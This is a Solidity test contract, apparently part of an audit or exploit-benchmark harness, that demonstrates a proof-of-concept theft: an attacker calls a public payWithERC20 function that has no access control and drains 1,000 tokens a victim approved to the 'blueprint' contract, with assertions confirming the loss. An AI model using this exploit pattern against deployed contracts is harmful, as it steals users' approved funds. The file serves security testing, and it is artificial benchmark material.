// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_256_L14b1_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        // Setup: enable token and set cost (normal admin setup)
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100);

        address victim = address(0xB0B);
        address attacker = address(0xA77AC4);

        // Victim has tokens and approves blueprint (normal setup for agent creation)
        mockToken.mint(victim, 1000);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000);

        // Register for measurement BEFORE funds move
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // Attacker exploits public payWithERC20 (no access control) to steal victim's approved tokens
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 1000, victim, attacker);

        // Assert harmful outcome: attacker gained, victim lost
        assertEq(mockToken.balanceOf(attacker), 1000, "attacker did not steal tokens");
        assertEq(mockToken.balanceOf(victim), 0, "victim did not lose tokens");
    }
}
